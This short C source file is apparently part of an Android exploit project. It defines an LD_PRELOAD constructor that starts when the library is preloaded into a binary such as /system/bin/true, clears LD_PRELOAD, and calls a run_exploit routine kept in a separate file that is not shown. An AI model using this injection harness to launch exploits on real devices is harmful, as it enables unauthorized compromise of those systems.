#include "common.h"

/*
 * LD_PRELOAD entry point.  The exploit runs inside the constructor of
 * /system/bin/true (or any other dynamically linked binary launched with
 * LD_PRELOAD=preload.so).  The real payload lives in main.c (run_exploit).
 */
__attribute__((constructor)) static void load(void) {
  static int started;
  if (started) {
    return;
  }
  started = 1;

  unsetenv("LD_PRELOAD");

  char *argv[2] = {
    "preload.so",
    NULL,
  };

  pr_success("preload starting pid=%d\n", getpid());
  run_exploit(1, argv);
}
